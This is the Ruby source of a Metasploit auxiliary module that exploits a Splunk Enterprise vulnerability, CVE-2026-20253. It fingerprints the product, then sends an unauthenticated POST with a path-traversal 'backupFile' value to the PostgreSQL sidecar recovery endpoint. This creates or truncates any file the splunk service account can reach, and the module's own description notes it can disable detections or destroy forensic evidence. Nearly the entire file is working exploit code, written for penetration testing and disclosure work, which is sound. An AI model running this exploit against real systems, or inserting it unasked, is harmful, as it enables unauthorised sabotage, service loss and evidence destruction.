# frozen_string_literal: true

##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report
  prepend Msf::Exploit::Remote::AutoCheck

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Splunk PostgreSQL Sidecar Recovery Backup Arbitrary File Creation and Truncation',
        'Description' => %q{
          This module abuses CVE-2026-20253 in Splunk Enterprise 10.0.0 through
          10.0.6 and 10.2.0 through 10.2.3. The PostgreSQL sidecar service
          exposes recovery endpoints without authentication, and the Splunk
          web interface proxies requests to it under /splunkd/__raw/. An
          unauthenticated attacker can therefore POST to the recovery backup
          endpoint with an arbitrary backupFile value. The value is passed to
          pg_dump as its output path, so path traversal creates an empty file
          at an arbitrary location, or truncates an existing file, with the
          privileges of the splunk service account.

          Truncating configuration files, scripts or logs can disable
          detections, break the platform or destroy forensic evidence. The
          PostgreSQL sidecar is enabled by default on Splunk Enterprise.
        },
        'Author' => [
          'Alex Hordijk', # Discovery
          'hikmat-m'      # Metasploit module
        ],
        'References' => [
          ['CVE', '2026-20253'],
          ['URL', 'https://advisory.splunk.com/advisories/SVD-2026-0603'],
          ['URL', 'https://labs.watchtowr.com/why-use-app-level-auth-when-every-database-has-auth-splunk-enterprise-cve-2026-20253-pre-auth-rce/']
        ],
        'DisclosureDate' => '2026-06-10',
        'License' => MSF_LICENSE,
        'Notes' => {
          'Stability' => [CRASH_SAFE, SERVICE_RESOURCE_LOSS],
          'Reliability' => [EVENT_DEPENDENT],
          'SideEffects' => [ARTIFACTS_ON_DISK, CONFIG_CHANGES]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(8000),
        OptString.new('TARGETURI', [true, 'The base path to the Splunk web interface', '/']),
        OptString.new('FILEPATH', [true, 'Absolute path of the file to create or truncate (Linux targets only)', '/tmp/msf-splunk-file']),
        OptString.new('DATABASE', [true, 'Database name sent to the recovery backup endpoint', 'search_metadata']),
        OptInt.new('TRAVERSAL_DEPTH', [true, 'Number of ../ segments used to escape the sidecar working directory', 9]),
        OptEnum.new('ACTION', [true, 'Operation to attempt on FILEPATH (the endpoint creates missing files and truncates existing ones)', 'CREATE', ['CREATE', 'TRUNCATE']])
      ]
    )

    # The recovery endpoints need no credentials; leaving these registered would
    # let the HTTP client retry a 401 challenge with user-supplied credentials or
    # append a framework-wide raw-headers file to our requests.
    deregister_options('HttpUsername', 'HttpPassword', 'HttpRawHeaders')
  end

  # Send a request with authentication negotiation disabled and any inherited
  # raw headers cleared, so credential material configured for other services is
  # never disclosed to the target.
  def send_unauthenticated(opts)
    datastore['HttpRawHeaders'] = nil
    datastore['HTTP::Auth'] = 'none'
    send_request_cgi(opts.merge('username' => nil, 'password' => nil, 'preferred_auth' => 'None'))
  end

  # A login page that names Splunk is the only product evidence available
  # without credentials. The response is returned so callers can tell a
  # connection failure apart from a product mismatch.
  def splunk_login_page
    send_unauthenticated('method' => 'GET', 'uri' => normalize_uri(target_uri.path, 'en-US', 'account', 'login'))
  end

  # Same product fingerprint as the companion scanner: the login response must
  # carry a Splunk server header, a splunkweb cookie or Splunk page content.
  def splunk_response?(res)
    return false unless res && res.code == 200

    res.headers['Server'].to_s.include?('Splunkd') ||
      res.get_cookies.to_s.include?('splunkweb') ||
      res.body.to_s.include?('Splunk')
  end

  # Record the Splunk Web service without overwriting details an existing
  # inventory entry may already carry.
  def report_splunk_service
    service = report_service(host: rhost, port: rport, proto: 'tcp', name: ssl ? 'https' : 'http')
    return unless service && service.info.to_s.empty?

    service.update(info: 'Splunk Web')
  end

  def backup_uri
    normalize_uri(target_uri.path, 'en-US', 'splunkd', '__raw', 'v1', 'postgres', 'recovery', 'backup')
  end

  def check
    @auto_check_passed = false

    # Identify the product first: a generic HTTP 400 or catch-all 200 from an
    # unrelated server must not be reported as a vulnerable Splunk instance.
    res = splunk_login_page
    return Exploit::CheckCode::Unknown('Connection failed') unless res
    return Exploit::CheckCode::Unknown('The target does not appear to be Splunk Enterprise') unless splunk_response?(res)

    # A malformed request distinguishes a reachable, unauthenticated endpoint
    # (HTTP 400) from a patched one that requires authentication (401/403).
    # The fixed-version behavior has not been verified against a patched build.
    res = send_unauthenticated({
      'method' => 'POST',
      'uri' => backup_uri,
      'ctype' => 'application/json',
      'authorization' => basic_auth('', ''),
      'data' => '{}'
    })

    return Exploit::CheckCode::Unknown('Connection failed') unless res

    case res.code
    when 400
      report_splunk_service
      @auto_check_passed = true
      Exploit::CheckCode::Appears('Splunk detected and the PostgreSQL sidecar recovery endpoint is reachable without authentication (HTTP 400)')
    when 200
      if res.body.to_s.match?(/backupFile|database|state/i)
        report_splunk_service
        @auto_check_passed = true
        Exploit::CheckCode::Appears('Splunk detected and the PostgreSQL sidecar recovery endpoint accepted an unauthenticated request (HTTP 200)')
      else
        Exploit::CheckCode::Unknown('HTTP 200 without a recognizable sidecar response body')
      end
    when 401, 403
      Exploit::CheckCode::Safe("The recovery endpoint requires authentication (HTTP #{res.code})")
    when 301, 302, 303
      Exploit::CheckCode::Unknown("The request was redirected (HTTP #{res.code}); check TARGETURI or whether a login is required")
    when 404
      Exploit::CheckCode::Unknown('The recovery endpoint was not found; the target may not be Splunk Enterprise 10.x')
    else
      Exploit::CheckCode::Unknown("Unexpected response (HTTP #{res.code})")
    end
  end

  def run
    # Do not create vulnerability or service records for a host that has not
    # been identified as Splunk independently of the endpoint's reply.
    res = splunk_login_page
    fail_with(Failure::Unreachable, 'Connection failed') unless res
    unless splunk_response?(res)
      fail_with(Failure::Unknown, 'The target does not appear to be Splunk Enterprise')
    end

    path = datastore['FILEPATH'].to_s
    unless path.start_with?('/') && path.length > 1
      fail_with(Failure::BadConfig, 'FILEPATH must be a non-empty absolute path (Linux targets only)')
    end

    depth = datastore['TRAVERSAL_DEPTH'].to_i
    fail_with(Failure::BadConfig, 'TRAVERSAL_DEPTH must be a positive integer') unless depth.positive?

    database = datastore['DATABASE'].to_s
    unless database.match?(/\A[A-Za-z0-9_.-]+\z/)
      fail_with(Failure::BadConfig, 'DATABASE may only contain letters, digits, dots, dashes and underscores')
    end

    # The sidecar runs pg_dump from its package directory; the traversal
    # escapes it and lands FILEPATH at the filesystem root.
    backup_file = ('../' * depth) + path.sub(%r{\A/+}, '')
    action = datastore['ACTION']
    print_status("#{action} #{path} as the splunk service account (backupFile: #{backup_file})")

    res = send_unauthenticated({
      'method' => 'POST',
      'uri' => backup_uri,
      'ctype' => 'application/json',
      'authorization' => basic_auth('', ''),
      'data' => {
        'database' => database,
        'backupFile' => backup_file
      }.to_json
    })

    fail_with(Failure::Unreachable, 'No response from the target') unless res

    case res.code
    when 200, 201, 202
      json = begin
        JSON.parse(res.body.to_s)
      rescue JSON::ParserError
        nil
      end
      fail_with(Failure::UnexpectedReply, "Unexpected response body: #{res.body.to_s[0, 200]}") unless json.is_a?(Hash) && json['id']

      if json['state'].to_s.match?(/fail|error/i)
        fail_with(Failure::UnexpectedReply, "The recovery operation reported state #{json['state']}")
      end

      # The recovery operation is asynchronous and the module cannot read the
      # file back; a queued job means pg_dump was handed the path.
      print_status("Recovery backup queued (id #{json['id']}, state #{json['state']}); verify #{path} on the target")
      report_splunk_service
      # The responder supplies the id; keep it short and safe before embedding
      # it in the note key (the database column is size-limited).
      op_id = json['id'].to_s.gsub(/[^A-Za-z0-9._-]/, '')[0, 64]

      # Key the note to this operation so a later run does not overwrite it.
      report_note(
        host: rhost,
        port: rport,
        proto: 'tcp',
        type: op_id.empty? ? 'splunk.cve_2026_20253' : "splunk.cve_2026_20253.#{op_id}",
        data: { action: action, path: path, backup_id: json['id'], state: json['state'] }
      )

      # AutoCheck records the vulnerability when its check passes; cover the
      # cases where AutoCheck is disabled or ForceExploit bypassed the check.
      unless datastore['AutoCheck'] && @auto_check_passed
        report_vuln(
          host: rhost,
          port: rport,
          proto: 'tcp',
          name: name,
          info: "CVE-2026-20253: unauthenticated recovery backup request accepted (state #{json['state']}; operation not verified)",
          refs: ['CVE-2026-20253']
        )
      end
    when 401, 403
      fail_with(Failure::NoAccess, "The recovery endpoint requires authentication (HTTP #{res.code}); the target appears patched")
    when 404
      fail_with(Failure::NotFound, 'The recovery endpoint was not found; the target may not be Splunk Enterprise 10.x')
    else
      fail_with(Failure::UnexpectedReply, "Unexpected response (HTTP #{res.code}): #{res.body.to_s[0, 200]}")
    end
  end
end
